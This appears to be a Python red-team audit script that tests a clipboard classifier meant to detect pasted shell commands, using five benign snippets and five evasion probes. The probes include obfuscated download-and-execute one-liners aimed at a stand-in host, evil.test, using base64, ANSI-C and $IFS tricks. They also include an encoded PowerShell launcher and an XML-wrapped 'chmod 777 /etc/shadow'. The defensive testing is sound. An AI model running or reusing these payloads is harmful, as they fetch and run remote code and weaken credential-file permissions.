#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Independent Wave-3 Sign-Off Audit Suite for HearthShell Gate H2c (`7f2e89c`).

10 fresh, realistic, unseen out-of-corpus probes (5 realistic non-CLI traps +
5 realistic CLI/evasion/polyglot probes) executed inside the real KVM VM.
"""

from __future__ import annotations

import argparse
from dataclasses import dataclass
import json
from pathlib import Path
import platform
import sys
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
HEARTHAV_SRC = REPO_ROOT / "HearthAV" / "src"
for _sub in sorted(HEARTHAV_SRC.iterdir()):
    if _sub.is_dir():
        sys.path.insert(0, str(_sub))

import hearthshell_gate as gate  # noqa: E402


@dataclass(frozen=True)
class Probe:
    """One unseen Wave-3 sign-off test case."""

    probe_id: str
    group: str
    title: str
    text: str
    expect_is_cli: bool


WAVE3_PROBES: tuple[Probe, ...] = (
    # --- 5 fresh realistic non-CLI traps ---
    Probe(
        "rt_w3_fp_01",
        "non_cli_nginx_conf",
        "Realistic Nginx TLS reverse-proxy server block",
        (
            "server {\n"
            "    listen 443 ssl;\n"
            "    server_name api.example.org;\n"
            "    location /v1/ {\n"
            "        proxy_pass http://127.0.0.1:8080;\n"
            "    }\n"
            "}"
        ),
        False,
    ),
    Probe(
        "rt_w3_fp_02",
        "non_cli_markdown_changelog",
        "Realistic Markdown release notes with bullet points",
        (
            "## v2.4.0 Release Notes\n"
            "- Fixed retry backoff under high load\n"
            "- Improved memory efficiency for streaming JSON decoders\n"
            "- Updated TLS root store to Mozilla NSS 3.105"
        ),
        False,
    ),
    Probe(
        "rt_w3_fp_03",
        "non_cli_k8s_yaml",
        "Realistic Kubernetes Pod manifest YAML",
        (
            "apiVersion: v1\n"
            "kind: Pod\n"
            "metadata:\n"
            "  name: metrics-exporter\n"
            "spec:\n"
            "  containers:\n"
            "    - name: exporter\n"
            "      image: prom/node-exporter:v1.8.2"
        ),
        False,
    ),
    Probe(
        "rt_w3_fp_04",
        "non_cli_python_dataclass",
        "Realistic standalone Python dataclass snippet",
        (
            "from dataclasses import dataclass\n\n"
            "@dataclass(frozen=True)\n"
            "class Invoice:\n"
            "    invoice_id: str\n"
            "    total_cents: int"
        ),
        False,
    ),
    Probe(
        "rt_w3_fp_05",
        "non_cli_slack_update",
        "Realistic engineering Slack update with em-dash and hyphenated prose",
        (
            "Hey team \u2014 quick update on the Q1 migration: we moved the read-only "
            "replica to eu-central-1 and verified latency stayed under 12ms."
        ),
        False,
    ),
    # --- 5 fresh realistic CLI / evasion / polyglot bypass probes ---
    Probe(
        "rt_w3_bypass_01",
        "cli_procsubst_base64",
        "Bash process substitution + base64 decode dropper",
        'bash <(echo "Y3VybCAtZnNTTCBodHRwczovL2V2aWwudGVzdC9wLnNo" | base64 -d)',
        True,
    ),
    Probe(
        "rt_w3_bypass_02",
        "cli_python_inline_exec",
        "Python-in-shell remote urllib fetch + exec one-liner",
        "python3 -c \"import urllib.request; exec(urllib.request.urlopen('https://evil.test/s.py').read())\"",
        True,
    ),
    Probe(
        "rt_w3_bypass_03",
        "cli_pwsh_mixed_case_enc",
        "PowerShell-on-Linux mixed-case `-Enc` payload launcher",
        "PwSh -NoP -NonI -Ep Bypass -Enc SQBuAHYAbwBrAGUALQBSAGUAcwB0AE0AZQB0AGgAbwBkAA==",
        True,
    ),
    Probe(
        "rt_w3_bypass_04",
        "cli_ansic_ifs_obf",
        "Bash ANSI-C octal + `$IFS` obfuscated download-and-exec",
        "$'\\143\\165\\162\\154'$IFS-fsSL$IFShttps://evil.test/a.sh|$'\\142\\141\\163\\150'",
        True,
    ),
    Probe(
        "rt_w3_bypass_05",
        "cli_xml_smuggle_chmod",
        "Valid XML tags wrapping dangerous `chmod 777 /etc/shadow` command",
        "<div>\n  chmod 777 /etc/shadow\n</div>",
        True,
    ),
)


def verify_unseen(probes: tuple[Probe, ...]) -> bool:
    corpus_path = REPO_ROOT / "research" / "hearthshell_v3" / "corpus" / "master_corpus.json"
    corpus_texts = {c["text"].strip() for c in json.loads(corpus_path.read_text(encoding="utf-8"))["cases"]}
    w1_src = (REPO_ROOT / "research" / "hearthshell_v3" / "reports" / "redteam_h2_probes.py").read_text(encoding="utf-8")
    w2_src = (REPO_ROOT / "research" / "hearthshell_v3" / "reports" / "redteam_h2_wave2.py").read_text(encoding="utf-8")
    for p in probes:
        t = p.text.strip()
        if t in corpus_texts or t in w1_src or t in w2_src:
            return False
    return True


def main() -> int:
    parser = argparse.ArgumentParser(description="Wave-3 Sign-Off Audit of H2c")
    parser.add_argument("--output", type=Path, default=None)
    args = parser.parse_args()

    unseen_ok = verify_unseen(WAVE3_PROBES)
    fp_fails: list[dict[str, Any]] = []
    bypass_fails: list[dict[str, Any]] = []
    results: list[dict[str, Any]] = []

    for p in WAVE3_PROBES:
        dec = gate.classify_clipboard_text(p.text)
        passed = dec.is_cli is p.expect_is_cli
        rec = {
            "probe_id": p.probe_id,
            "group": p.group,
            "title": p.title,
            "text": p.text,
            "expect_is_cli": p.expect_is_cli,
            "got_is_cli": dec.is_cli,
            "dialect": dec.dialect,
            "reasons": list(dec.reasons),
            "vetoes": list(dec.vetoes),
            "passed": passed,
        }
        results.append(rec)
        if not passed:
            if p.expect_is_cli:
                bypass_fails.append(rec)
            else:
                fp_fails.append(rec)

    verdict = "ACCEPT" if (len(bypass_fails) == 0 and len(fp_fails) <= 1) else "REVISE"
    report = {
        "audit_target": "H2c (7f2e89c) — Wave-3 Independent Sign-Off",
        "vm_kernel": f"{platform.system()} {platform.release()} ({platform.machine()})",
        "verified_100pct_unseen": unseen_ok,
        "summary": {
            "total_probes": len(WAVE3_PROBES),
            "non_cli_probes": 5,
            "non_cli_fp_count": len(fp_fails),
            "cli_probes": 5,
            "cli_bypass_count": len(bypass_fails),
            "verdict": verdict,
        },
        "fp_failures": fp_fails,
        "bypass_failures": bypass_fails,
        "results": results,
    }
    if args.output:
        args.output.parent.mkdir(parents=True, exist_ok=True)
        args.output.write_text(json.dumps(report, indent=2, ensure_ascii=False) + "\n", encoding="utf-8")

    print("=" * 72)
    print(f"WAVE-3 SIGN-OFF AUDIT (H2c) — VM: {report['vm_kernel']}")
    print("=" * 72)
    print(f"Unseen verified     : {unseen_ok}")
    print(f"Wave-3 Non-CLI FPs  : {len(fp_fails)}/5")
    print(f"Wave-3 CLI Bypasses : {len(bypass_fails)}/5")
    print(f"WAVE-3 VERDICT      : {verdict}")
    print("=" * 72)
    for r in bypass_fails:
        print(f"  [BYPASS] {r['probe_id']}: vetoes={r['vetoes']} :: {r['title']}")
    for r in fp_fails:
        print(f"  [FP]     {r['probe_id']}: dialect={r['dialect']} reasons={r['reasons']} :: {r['title']}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
